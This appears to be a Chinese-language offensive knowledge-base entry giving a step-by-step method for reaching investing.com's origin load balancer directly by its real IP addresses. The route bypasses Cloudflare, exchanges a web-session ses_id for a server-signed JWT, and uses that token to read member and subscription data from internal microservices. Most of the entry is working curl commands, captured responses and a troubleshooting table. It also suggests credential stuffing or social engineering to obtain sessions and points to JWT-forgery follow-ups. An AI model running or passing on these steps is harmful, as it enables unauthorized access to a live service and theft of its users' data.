# 免 CF 源站 LB 上 auth API 接受 ses_id 换发真实签名 JWT

## 一句话

公网 `auth.api.investing.com` 被 Cloudflare 整体 403，但同一 auth 服务在 GCP 源站 LB（`35.201.99.42`，`server: istio-envoy`）上对公网直连开放；
用它 + 一个 www 会话的 `ses_id`，可 `POST /investing.auth.Auth/Login` 换出**服务端真实签名的 HS256 JWT**，该 JWT 在 `endpoints.*` 微服务被正常接受，
从而读到会员资料与订阅画像，全程跳过 CF 的 WAF/限流/challenge。

这是**两个独立缺陷的叠加**：
- 边缘防护绕过：源站 LB 未做 CF 源段 ACL / Authenticated Origin Pull，vhost 路由按 Host 头；
- 会话换票面暴露：换票端点把低权限 Web 会话直接升级为跨微服务通用签名令牌。

## 前置条件

| 项 | 说明 |
|---|---|
| 会话 | 一个有效的 www 登录会话，从 Cookie 取 `ses_id`（来源不限：弱口令、口令填充、社工；也可只用自己注册的号，足够验证） |
| 源站 LB IP | 本例 `35.201.99.42`（auth 链路入口）；同族 API 网关为 `34.149.87.153` |
| 凭据/CSRF | 换票不需要额外账号密码、不需要 CSRF token，`ses_id` 即是凭据 |
| 本机网络 | 有 TUN/全局代理时必须 `--noproxy "*"`；URL 用 IP 字面量、不发 SNI |

请求形态三要素（与通用源站直连条目一致）：
1. URL 用 IP 字面量：`https://35.201.99.42/<path>`
2. 不发 SNI（IP 字面量下 curl.exe/Windows schannel 天然不发）
3. 业务主机放 `Host` 头，由 LB 做 vhost 路由

## 步骤 1 — 公网基线（证明 CF 拦死）

```bash
curl -sS -k -o NUL -w '%{http_code} %{size_download}\n' --noproxy '*' \
  -H 'Content-Type: application/json' -H 'domain-id: www' \
  -X POST --data '{"Token":"<SES_ID>","Type":"UAPI"}' \
  https://auth.api.investing.com/investing.auth.Auth/Login
```

期望：`403`，正文为 Cloudflare 拦截页，**没有**业务 JSON。

## 步骤 2 — 源站 LB 换票（决定性一步）

```bash
curl -sk --noproxy '*' -D - \
  -H 'Host: auth.api.investing.com' \
  -H 'Content-Type: application/json' \
  -H 'domain-id: www' \
  -X POST --data '{"Token":"<SES_ID>","Type":"UAPI"}' \
  https://35.201.99.42/investing.auth.Auth/Login
```

期望响应：

```
HTTP/1.1 200 OK
server: istio-envoy
Via: 1.1 google
（无 cf-ray / cf-mitigated）

{"Token":"eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<...>"}   # 约 975B
```

判据：
- `server: istio-envoy` + `Via: 1.1 google` + 无任何 CF 头 → 确实打到了源站；
- 返回的是 JWT 而不是 401/403 → 换票面成立。

失败特征：出现 `server: cloudflare` / `cf-ray` 说明流量仍走 CF 边缘（`--noproxy` 没加、或用了 `--resolve domain:443:IP` 带上了 SNI）。
`domain-id: www` 必须带，缺了会走错域或鉴权失败。

## 步骤 3 — 验证 JWT 是服务端真实签名

```bash
python -c "import base64,json,sys;t=sys.argv[1].split('.')[1];print(json.loads(base64.urlsafe_b64decode(t+'='*(-len(t)%4))))" '<JWT>'
```

本次实测 payload：

```json
{"exp":1793998035,"iat":1793994435,"iss":"investing.com","jti":"121899",
 "user_id":121899,"AuthnSystemToken":"","AuthnSessionToken":"","DeviceToken":"",
 "UapiToken":"<REDACTED>"}
```

判据：
- `user_id` == 你登录的账号 id，`jti` 同值；
- `exp - iat` ≈ 3600（服务端设定的有效期）；
- 签名为 HS256，密钥不在客户端 —— 无法本地伪造，只能由该端点换出。

## 步骤 4 — 用 JWT 打下游微服务（端到端利用）

```bash
JWT='<步骤2 拿到的 Token>'

# 会员资料
curl -sk --noproxy '*' -H 'Host: endpoints.investing.com' \
  -H "Authorization: Bearer $JWT" \
  "https://34.149.87.153/users/v1/users/members/<USER_ID>?domain_id=1"

# 订阅 / 账单画像
curl -sk --noproxy '*' -H 'Host: endpoints.investing.com' \
  -H "Authorization: Bearer $JWT" \
  "https://34.149.87.153/users/v1/user-data-profile?domain_id=1"
```

实测回显（个人名已脱敏）：

```json
// GET /users/v1/users/members/121899?domain_id=1  → 200
{"author":{"author_kind":"member"},"display_name":"<REDACTED>","id":"101121899",
 "kind":"member","member":{"bio":"","join_date":"2014-01-31","nick_name":null,
 "website_url":null},"status":"active"}

// GET /users/v1/user-data-profile?domain_id=1     → 200, 949B（订阅/账单画像）
```

> 该 JWT 也可走公网 `https://endpoints.investing.com`（带浏览器 UA 过 CF），
> 但源站 LB 通道更稳且完全不受 CF 限流影响。

## 负向对照（必做）

```bash
for id in 1 2 10 me; do
  curl -sk --noproxy '*' -H 'Host: endpoints.investing.com' \
    -H "Authorization: Bearer $JWT" \
    "https://34.149.87.153/users/v1/users/members/$id?domain_id=1" \
    -o /dev/null -w "$id %{http_code}\n"
done
```

结果：全部 `404 {"message":"unknown user id"}`。

结论：本链路是「换**自己**的票读**自己**的资料」，**不是** IDOR。
它的价值在于（a）拿到一个跨微服务通用签名令牌，跳过 CF；（b）把任何形式的 www 会话（含低权限、含被口令填充拿到的）升级为可直接调 `/users/v1/*` 的 API 身份。
要读他人数据仍需另找不校验归属的接口（同网关曾出现 JWT 不验签类问题，见关联条目）。

## 失败原因对照表

| 现象 | 原因 | 处置 |
|---|---|---|
| 403 + `cf-ray` / `server: cloudflare` | 仍在 CF 边缘 | 加 `--noproxy "*"`；URL 改 IP 字面量；去掉 `--resolve domain:443:IP` |
| 404 空体 | Host 不在该 LB 的 vhost 表 / IP 不是 auth 链路入口 | DoH 逐子域解 A，找共用 LB 的 IP；换 Host |
| 400/401 + 业务 JSON | 已穿过边缘，进到鉴权层 | 检查 ses_id 是否过期、`domain-id` 是否带了 `www`、body 字段名 `Token`/`Type` 是否正确 |
| 200 但 `Token` 为空或缺字段 | ses_id 失效或非登录态 | 回 www 重新登录取新 ses_id |
| 连接超时 | 源站 LB 加了 CF 源段 ACL 或已下线 | 本手法不成立，止损 |

## 根因

- 源站 LB 公网 443 直连开放，不校验 `CF-Connecting-IP`、不要求 Authenticated Origin Pull（mTLS），按 `Host` 头路由到业务后端 → CF 的 WAF/rate-limit/managed challenge/bot management 对攻击者整段失效。
- auth 服务的 `investing.auth.Auth/Login` 把 `ses_id`（一个可在 www 域被设置的会话标识）当作可兑换凭据，且签发的 JWT 使用同一 HS256 密钥被 `endpoints.*` 全部微服务信任 → 单点会话泄漏即可横向到整个 API 面。

## 关系

- 源站 LB 直连的通用手法（多 IP、Host 差分、反证 default server）见 KB `cloudflare-前置站源站-lb-直连整段绕过边缘防护-gcp-istio-envoy-ip-字面量-url`（该条覆盖 `34.149.87.153` 上的 api/gql/endpoints，不含 auth 主机与换票面）。
- 同一 `35.201.99.42` 上的 `api.investing.com` 未授权 `/metrics`、`/debug/pprof/*` 属另外两条 info-leak 条目。
- 供 `ses_id` 的来源面：www 登录口弱口令 / 无频控口令猜测条目。
- 若换回的 JWT 在某些微服务上不验签（历史上出现过），可进一步伪造 `user_id` 做越权，见对应 auth-bypass 条目。

## 采集记录

2026-11-07 03:45 UTC，Windows 执行机 python313 requests / curl.exe 8.x，`--noproxy "*"`，URL 用 IP 字面量 + Host 头。